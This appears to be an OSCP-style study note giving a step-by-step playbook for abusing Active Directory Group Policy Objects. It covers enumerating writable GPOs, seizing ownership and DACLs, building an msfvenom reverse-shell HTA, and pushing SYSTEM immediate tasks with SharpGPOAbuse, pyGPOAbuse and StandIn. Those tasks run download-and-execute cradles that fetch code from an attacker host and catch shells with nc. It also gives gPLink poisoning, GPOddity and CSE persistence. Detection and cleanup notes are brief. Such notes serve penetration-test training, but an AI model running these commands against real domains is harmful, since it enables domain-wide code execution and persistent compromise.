# GPO Abuse

## When

You control a **Group Policy Object** — `GenericAll`, `GenericWrite`, `WriteDACL`, `WriteOwner`, or `WriteProperty` on a specific attribute — and the GPO is **linked** to a container that holds your targets. BloodHound shows it as an edge on a GPO node, not on a user or a computer.

You also land here with `WriteGPLink` on an OU, a site or the domain: you do not need to touch the GPO at all, you change what the container points at.

> This is the AD equivalent of "local admin on every host at once": one object, code execution as SYSTEM on everything the GPO applies to.

## Goal

Turn write access on a GPO — or on a GPO link — into command execution, a local admin, or a privilege, on the machines the policy reaches, without touching each host individually.

## How it works

A GPO is **two halves**, and both must change for the setting to be applied:

```text
Group Policy Container (GPC)   LDAP object: CN=Policies,CN=System,DC=<domain>,DC=<tld>
                               versionNumber, gPCFileSysPath, gPCMachineExtensionNames
Group Policy Template (GPT)    files: \\<domain>\SYSVOL\<domain>\Policies\{<GUID>}\
                               GPT.ini, Machine\Preferences\ScheduledTasks\ScheduledTasks.xml
```

- The **GPT** holds the payload: an immediate task, a startup script, a local-group change, a registry key.
- The **GPC** holds the `versionNumber`. Clients compare it with their local copy: if it did not change, they do not re-read SYSVOL and nothing runs.
- `gPCMachineExtensionNames` / `gPCUserExtensionNames` tell the client **which client-side extension (CSE) to load**. A payload whose CSE is not registered in that attribute is silently ignored.
- `gPCFileSysPath` points at the SYSVOL folder. If you can rewrite it, you can serve the GPT from your own SMB server instead (GPOddity).

### versionNumber

A single 32-bit integer, two 16-bit halves:

```text
0xHHHHLLLL     HHHH = computer version    LLLL = user version
GPT.ini        Version=65538   →  computer 1, user 2
```

> Bump the half that matches the side you edited, in **both** the GPC attribute and `GPT.ini`. A mismatch makes the client re-read once and then stop trusting the version.

### CSE GUIDs you actually need

```text
Scheduled Tasks (immediate task)   {AADCED64-746C-4633-A97C-D61349046527}  + {CAB54552-DEEA-4691-817E-ED4A4D1AFC72}
Security (GptTmpl.inf)             {827D319E-6EAC-11D2-A4EA-00C04F79F83A}  + {803E14A0-B4FB-11D0-A0D0-00A0C90F574B}
Registry (Registry.xml)            {35378EAC-683F-11D2-A89A-00C04FBBCFA2}  + {53D6AB1B-2488-11D1-A28C-00C04FB94F17}
Scripts (startup / logon)          {42B5FAAE-6536-11D2-AE5A-0000F87571E3}  + {40B6664F-4972-11D1-A7CA-0000F87571E3}
Software Installation (.msi)       {C6DC5466-785A-11D2-84D0-00C04FB169F7}
Services (preference)              {CC5746A9-9B74-4BE5-AE2E-64379C86E0E4}
```

> The first GUID of each pair is the CSE, the second is the administrative-side snap-in. **GUIDs must be sorted case-insensitive ascending** inside the attribute, otherwise the CSE is skipped. This is why hand-editing `gPCMachineExtensionNames` fails more often than the payload itself.

> The Scheduled Tasks CSE is `gpprefcl.dll`. It runs in the **local SYSTEM** context on every refresh and calls the Task Scheduler API for each task in `ScheduledTasks.xml`.

### Rights required

| Right | Where | Gives |
| --- | --- | --- |
| `GenericAll` / `GenericWrite` | GPO object | edit the GPO, including SYSVOL |
| `WriteDACL` | GPO object | grant yourself `GenericAll` |
| `WriteOwner` | GPO object | take ownership, then `WriteDACL` |
| `WriteProperty` on `gPCFileSysPath` | GPO object | point the GPT at your server (GPOddity) |
| `WriteProperty` on `versionNumber` | GPO object | force a refresh without touching the files |
| `WriteGPLink` / `Manage Group Policy Links` | domain / OU / site | link a GPO you control, or poison the link (OUned) |

> **Controlling a GPO is not enough.** An unlinked GPO applies to nothing. Check `gPLink` on the domain and on the OUs before you spend time on the payload.

> The owner of an object always has implicit `WRITE_DAC`, so `WriteOwner` is a two-step path: own it, then rewrite the DACL.

> `adminCount=1` objects (Domain Admins, DCs, most privileged accounts) **do not inherit** ACEs from their parent container. That is the limit of plain ACL inheritance on an OU — and the reason gPLink poisoning exists.

## Enumeration

### From Kali

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --query "(objectClass=groupPolicyContainer)" "displayName gPCFileSysPath versionNumber gPCMachineExtensionNames"
```

> Lists every GPO with its SYSVOL path, version and registered CSEs. The GUID is the `{...}` part of `gPCFileSysPath`.

```shell
impacket-dacledit -action read -target-dn "CN={<gpo-guid>},CN=Policies,CN=System,DC=<domain>,DC=<tld>" -dc-ip <dc-ip> <domain>/<user>:'<pass>'
```

> A GPO has **no `sAMAccountName`**: use `-target-dn`, not `-target`. This is the mistake that makes the command fail with "target not found".

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --query "(objectClass=domain)" "gPLink"
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --query "(objectClass=organizationalUnit)" "name gPLink"
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --query "(objectClass=site)" "name gPLink"
```

> `gPLink` tells you which containers the GPO is linked to, and therefore which hosts it reaches. Sites are easy to forget and often the least protected.

```shell
# every GPO that already ships a scheduled task
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> \
  --query "(&(objectClass=groupPolicyContainer)(gPCMachineExtensionNames=*AADCED64-746C-4633-A97C-D61349046527*))" "displayName"
```

> A GPO that already has the task CSE registered needs only the XML edited — no attribute surgery.

### From BloodHound

```text
Edges on a GPO node:   GenericAll, GenericWrite, WriteDACL, WriteOwner
Edges on an OU/site:   WriteGPLink, GenericWrite, GenericAll
```

> Mark your user as Owned and run **Shortest Paths to Domain Admins**. A GPO edge is often the last hop: `user → GPO → computer → Domain Admin`.

### From the host (PowerView)

```powershell
Get-DomainGPO | select displayname,gpcfilesyspath
Get-DomainGPO -Identity "<gpo-name>" | select displayname,gpcfilesyspath
```

```powershell
Get-DomainGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} |
  ? {$_.ActiveDirectoryRights -match "GenericAll|GenericWrite|WriteDacl|WriteOwner|WriteProperty"}
```

> The one-liner that finds every GPO you can write to. `-ResolveGUIDs` translates the GUIDs, otherwise the output is unreadable.

```powershell
Get-DomainOU | select name,gplink
Get-Domain | select gplink
```

> Which containers the GPO is linked to. Full function list: [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/Powerview.ps1|Powerview.ps1]].

### From the host (StandIn)

```powershell
StandIn.exe --gpo --filter <gpo-name> --acl
StandIn.exe --gpo --filter <gpo-name> --acl --domain <domain> --user <user> --pass '<pass>'
```

> Prints the GPO's path, version and every ACE in readable form. `--gpo` alone lists all GPOs; `--filter` is a wildcard on the display name.

### What to look at in SYSVOL

```shell
smbclient //<dc>/SYSVOL -U '<domain>/<user>%<pass>' -c 'recurse ON; ls'
```

```text
Machine\Preferences\ScheduledTasks\ScheduledTasks.xml   immediate tasks
Machine\Scripts\Startup\                                 startup scripts
Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf         local groups, user rights
Machine\Preferences\Registry\Registry.xml                autoruns
Machine\Preferences\Services\Services.xml                service binary paths
Machine\Preferences\Drives\Drives.xml                    mapped drives
User\Scripts\Logon\                                      logon scripts
```

> Readable by every domain user. Even without write access this is loot: `cpassword` in `Groups.xml` / `Services.xml` / `ScheduledTasks.xml` is AES-encrypted with a **published** key — `gpp-decrypt` recovers it.

## Attacks

### Variables

| Placeholder | Meaning | Example |
| --- | --- | --- |
| `<gpo-name>` | `displayName` of the GPO | `DEFAULT DOMAIN POLICY` |
| `<gpo-guid>` | GUID in `gPCFileSysPath` | `{31B2F340-016D-11D2-945F-00C04FB984F9}` |
| `<gpo-dn>` | `CN={<gpo-guid>},CN=Policies,CN=System,DC=<domain>,DC=<tld>` | — |
| `<da-account>` | a real Domain Admin, used as task author | `<domain>\administrator` |
| `<target-fqdn>` | one host, for filtered tasks | `dc01.<domain>.<tld>` |
| `<your-ip>` / `<lport>` | listener | `10.10.14.5` / `4443` |

### 1. Take control of the GPO (WriteOwner → WriteDACL)

```shell
impacket-owneredit -action write -new-owner <user> -target-dn "<gpo-dn>" -dc-ip <dc-ip> <domain>/<user>:'<pass>'
impacket-dacledit -action write -rights FullControl -principal <user> -target-dn "<gpo-dn>" -dc-ip <dc-ip> <domain>/<user>:'<pass>'
```

> Skip this step if BloodHound already gives you `GenericAll` / `GenericWrite` on the GPO. `dacledit` writes a `.bak` of the DACL before modifying it: keep it, it is your rollback.

### 2. Build the payload

```shell
msfvenom -p windows/x64/shell_reverse_tcp lhost=<your-ip> lport=<lport> -f hta-psh > file.hta
python3 -m http.server 80
```

> `-f hta-psh` produces an HTA that runs a PowerShell cradle: `mshta http://<your-ip>/file.hta` executes it. Any cradle works — a `.ps1` with `IEX(New-Object Net.WebClient).DownloadString(...)`, or a `-enc` base64 command (UTF-16LE, see [[OSCP/TTP/🧩 Pre-exploitation/Shells/Windows/Windows Shells|Windows Shells]]).

> `mshta` is signed by Microsoft and rarely blocked. If it is, `rundll32`, `regsvr32 /s /u /i:<url> scrobj.dll`, or a `.bat` that calls `certutil` all work as the `--Command`.

### 3. SharpGPOAbuse (from a Windows host)

```powershell
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "System-Update" --Author <da-account> `
  --Command "powershell" --Arguments "mshta http://<your-ip>/file.hta" `
  --GPOName "<gpo-name>"
```

> `--AddComputerTask` creates an **immediate task** that runs as `SYSTEM` on every computer the GPO applies to. `--AddUserTask` runs as the logged-on user instead.

| Flag | Use |
| --- | --- |
| `--TaskName` | name shown in Task Scheduler |
| `--Author` | cosmetic, but use a real DA: `<domain>\administrator` |
| `--Command` / `--Arguments` | the executable and its arguments, quoted separately |
| `--GPOName` | `displayName`, not the GUID |
| `--FilterEnabled --TargetDnsName <target-fqdn>` | run only on one host |
| `--DomainController` / `--Domain` | when auto-detection fails |
| `--Force` | overwrite an existing file in SYSVOL |

Other attack types of the same tool:

```powershell
# local admin on every host the GPO reaches
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount <user> --GPOName "<gpo-name>"

# startup script (runs at boot, persistent)
.\SharpGPOAbuse.exe --AddComputerScript --ScriptName update.bat --ScriptContents "powershell -nop -w hidden -c \"IEX(New-Object Net.WebClient).DownloadString('http://<your-ip>/a.ps1')\"" --GPOName "<gpo-name>"

# user right, e.g. SeDebugPrivilege
.\SharpGPOAbuse.exe --AddUserRights --UserRights "SeDebugPrivilege,SeTakeOwnershipPrivilege" --UserAccount <user> --GPOName "<gpo-name>"
```

> `--AddComputerScript` and `--AddLocalAdmin` are **persistent**: they re-apply at every refresh. The immediate task fires once. Prefer the task on an exam, and clean up.

### 4. pyGPOAbuse (from Kali, no Windows host)

```shell
pygpoabuse <domain>/<user>:'<pass>' -gpo-id "<gpo-guid>" -dc-ip <dc-ip> \
  -taskname "Security Update" -command 'net localgroup administrators <domain>\<user> /add'
```

> Same immediate task, written straight from Linux. Default behaviour (no `-command`) adds a local admin. `-powershell` wraps the command in PowerShell, `-user` creates a user task, `-hashes :<ntlm>` authenticates with a hash, `-description` sets the task comment.

```shell
pygpoabuse <domain>/<user>:'<pass>' -gpo-id "<gpo-guid>" -dc-ip <dc-ip> \
  -taskname "Security Update" -command 'net localgroup administrators <domain>\<user> /add' \
  -filter-enabled -target-dns-name <target-fqdn>
```

> `-filter-enabled -target-dns-name` limits execution to one host: the difference between a quiet exam step and rebooting the whole domain.

### 5. StandIn (from a Windows host, no upload of a second tool)

```powershell
StandIn.exe --gpo --filter "<gpo-name>" --tasktype computer --taskname "Update" `
  --author "<domain>\administrator" --command "C:\Windows\System32\cmd.exe" `
  --args "/c powershell -nop -w hidden -c \"IEX(New-Object Net.WebClient).DownloadString('http://<your-ip>/a.ps1')\""
```

> Same immediate task, plus `--target <target-fqdn>` to filter to one host. StandIn also does the other vectors in one binary:

```powershell
StandIn.exe --gpo --filter "<gpo-name>" --localadmin <user>
StandIn.exe --gpo --filter "<gpo-name>" --setuserrights <user> --grant "SeDebugPrivilege,SeLoadDriverPrivilege"
StandIn.exe --gpo --filter "<gpo-name>" --increase --tasktype computer
```

> `--increase` bumps the version number alone: useful when the files are already in place and only the refresh is missing.

### 6. Force the refresh

```powershell
gpupdate /force
```

> Run it **on the target**, not on your machine. Without it, wait for the default refresh: 90 minutes ± a random 0–30 minutes. On the DC the interval is shorter (5 minutes for some extensions).

> No shell on the target? Bump `versionNumber` again (`StandIn --increase`, or `pygpoabuse` a second time) and wait. The client re-reads on its own schedule.

### 7. Catch the shell

```shell
rlwrap nc -lnvp <lport>
```

```text
C:\Windows\system32> whoami
nt authority\system
```

### 8. Clean up

```shell
pygpoabuse <domain>/<user>:'<pass>' -gpo-id "<gpo-guid>" -dc-ip <dc-ip> --cleanup
```

> SharpGPOAbuse and StandIn have **no cleanup flag**: delete the task from `ScheduledTasks.xml` in SYSVOL and bump `versionNumber` in the GPC and `GPT.ini`, or accept the artefact. A leftover task is a change to the target and a detection signal.

### 9. Other vectors, when the immediate task is blocked

| Vector | File in the GPT | Effect | Tool |
| --- | --- | --- | --- |
| Startup script | `Machine\Scripts\Startup\*.bat` | runs as SYSTEM at boot | SharpGPOAbuse `--AddComputerScript` |
| Logon script | `User\Scripts\Logon\*.bat` | runs as the user at logon | SharpGPOAbuse `--AddUserScript` |
| Local admin | `GptTmpl.inf` → `[Group Membership]` | adds a user to `BUILTIN\Administrators` | SharpGPOAbuse `--AddLocalAdmin`, StandIn `--localadmin` |
| User rights | `GptTmpl.inf` → `[Privilege Rights]` | `SeDebugPrivilege`, `SeTakeOwnershipPrivilege`, `SeImpersonatePrivilege` | SharpGPOAbuse `--AddUserRights` |
| Registry autorun | `Registry.xml` | `Run` key, or a service `ImagePath` | manual / GroupPolicyBackdoor |
| Service | `Services.xml` | replaces a service binary path | manual / GroupPolicyBackdoor |
| MSI | `Software Installation` | installs a package as SYSTEM | manual |

> `GptTmpl.inf` is the quietest of the set: no process is spawned at refresh, the change lands in the local security database and takes effect at next logon. It is also the one that survives a reboot.

> `SeImpersonatePrivilege` granted domain-wide is a Potato on every host at once — see [[OSCP/TTP/🔐 Post-exploitation/Privilege Escalation/Windows/SeImpersonatePrivilege|SeImpersonatePrivilege]].

### 10. gPLink poisoning (WriteGPLink on an OU, site or domain)

You do not need write access on any GPO. You rewrite the container's `gPLink` so it points at a **GPC you serve yourself**, and the clients in that container fetch both the LDAP object and the SYSVOL files from you.

```text
gPLink = [LDAP://cn={<guid>},cn=policies,cn=system,DC=<domain>,DC=<tld>;0]
```

Prerequisites:

```text
WriteGPLink / GenericWrite / GenericAll on the OU, site or domain
A machine account with an LDAP SPN      → simulate the GPC over LDAP
A machine account with a HOST SPN       → simulate the GPT over SMB
A DNS record pointing that account at you
```

```shell
python3 OUned.py --config config.ini
python3 OUned.py --config config.ini --clean cleaning/<timestamp>/
```

> `config.ini` carries `ou-dn`, the credentials with `WriteGPLink`, the machine account and its NT hash or AES key, the SMB share and interface, and the command to run. OUned bundles its own LDAP and multiplexing SMB servers, so no port forwarding is needed.

> This is the only path that reaches `adminCount=1` objects: inheritance is irrelevant because the container itself now points elsewhere. It is also the path for **sites**, which are rarely audited.

### 11. GPOddity (gPCFileSysPath rewrite + NTLM relay)

If you can write `gPCFileSysPath` but not the SYSVOL files, point the GPT at an SMB server you control and serve the malicious template to the machine account that comes to fetch it.

```ini
[GENERAL]
gpo_guid=8836DD9A-404E-4572-BA04-E779D9ED320C
domain=corp.com
dc-fqdn=ad01-dc.corp.com
username=adm-qroland
password=Password1!

[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=192.168.123.20
smb-nt=7facdc498ed1680c4fd1448319a8c04f
smb-share=gpoddity
smb-iface=eth0

[COMMANDS]
command=whoami > C:\OUT.txt
command-type=computer
command-shell=cmd
```

```shell
python3 gpoddity.py --config config.ini
python3 gpoddity.py --clean cleaning/<timestamp>/ --config config.ini
```

> `smb-mode=embedded` starts GPOddity's own SMB server; `domain` uses a share on another machine you already control. It restores the original `gPCFileSysPath` on exit — if it crashes, the `cleaning/` folder holds the value to put back.

> The incoming authentication is a **machine account** (`DC$`, `WS01$`). That is why this pairs with [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay|NTLM Relay]]: you can relay it instead of serving the GPT.

### 12. CSE abuse for persistence

The CSE list itself is an attack surface: register a CSE GUID that points at a DLL you control, and the Group Policy engine loads it on every refresh.

```text
gPCMachineExtensionNames  → add your CSE GUID pair
```

> Advanced and loud: it needs a DLL on the target and a matching CSE registration. Use it to understand why `gPCMachineExtensionNames` matters, not as an exam step.

## Detection and opsec

```text
5136  directory service change   gPCMachineExtensionNames / gPCUserExtensionNames / versionNumber
5145  detailed file share        write to \\<domain>\SYSVOL\...\ScheduledTasks.xml
4662  directory access           nTSecurityDescriptor modified on the GPO
```

> The two events that catch almost every variant: a `5136` on `gPCMachineExtensionNames` and a `5145` write to `ScheduledTasks.xml`. Both are generated by the legitimate tools too — there is no "quiet" GPO abuse, only a fast one.

> Prefer the immediate task over a startup script: it fires once, so the artefact stops mattering after the refresh. Prefer `GptTmpl.inf` when you need the change to survive a reboot without a process.

## Common mistakes

```text
GPO not linked to any container      → nothing ever applies; check gPLink first
Only the LDAP object modified        → versionNumber unchanged, clients never re-read SYSVOL
Only SYSVOL modified                 → same: the version is what triggers the refresh
CSE GUID missing from gPCMachineExtensionNames → payload in SYSVOL is ignored
CSE GUIDs out of order               → same: the list must be sorted ascending
dacledit -target on a GPO            → a GPO has no sAMAccountName; use -target-dn
gpupdate /force on the wrong host    → it must run on the machine that should apply the GPO
Immediate task expected to persist   → it fires once per refresh; use a startup script for persistence
Task runs as the user, not SYSTEM    → --AddUserTask instead of --AddComputerTask
SYSVOL write denied                  → GPOddity, or a different GPO
Target has adminCount=1              → inheritance is blocked; use gPLink poisoning (OUned)
Task left behind                     → artefact and detection signal; clean up
```

## Next

| Finding | Go to |
| --- | --- |
| SYSTEM shell on a member server | dump LSASS, then move again |
| SYSTEM on the DC | read `proof.txt` directly |
| Local admin added domain-wide | `nxc smb <range>` to confirm, then [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] |
| `WriteGPLink` on an OU or site | OUned — reaches `adminCount=1` objects |
| `WriteProperty` on `gPCFileSysPath` | GPOddity, or [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay\|NTLM Relay]] |
| `cpassword` in SYSVOL | `gpp-decrypt`, then re-spray |
| No GPO edge at all | back to [[OSCP/TTP/🗄️ Active Directory/Playbook\|Playbook]] Step 3 |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/Powerview.ps1|Powerview.ps1]] — `Get-DomainGPO`, `Get-ObjectAcl`
- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/Bloodhound|Bloodhound]] — the GPO and `WriteGPLink` edges
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Scheduled Tasks & Services|Scheduled Tasks & Services]] — the same task mechanism, one host at a time
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay|NTLM Relay]] — the GPOddity path
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/DCSync|DCSync]] — the other way to finish from an ACL edge
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Playbook]] — where this fits in the order of work

## Seen in

- **Vault** (PG Active Directory) — `WriteOwner` on *DEFAULT DOMAIN POLICY*, taken over with `owneredit` + `dacledit`, then `SharpGPOAbuse --AddComputerTask` with an `mshta` HTA payload → `nt authority\system`. [[OSCP/Proving Grounds/Active Directory/Vault/Privilege Escalation|Privilege Escalation]]

## References

- https://github.com/FSecureLABS/SharpGPOAbuse
- https://github.com/Hackndo/pyGPOAbuse
- https://github.com/FuzzySecurity/StandIn
- https://github.com/synacktiv/GPOddity
- https://github.com/synacktiv/OUned
- https://github.com/synacktiv/GroupPolicyBackdoor
- https://specterops.io/blog/2018/02/26/a-red-teamers-guide-to-gpos-and-ous
- https://www.thehacker.recipes/ad/movement/group-policies
- https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpod/896f59a5-5b72-4fb5-b1d4-8d007fdd6cb3
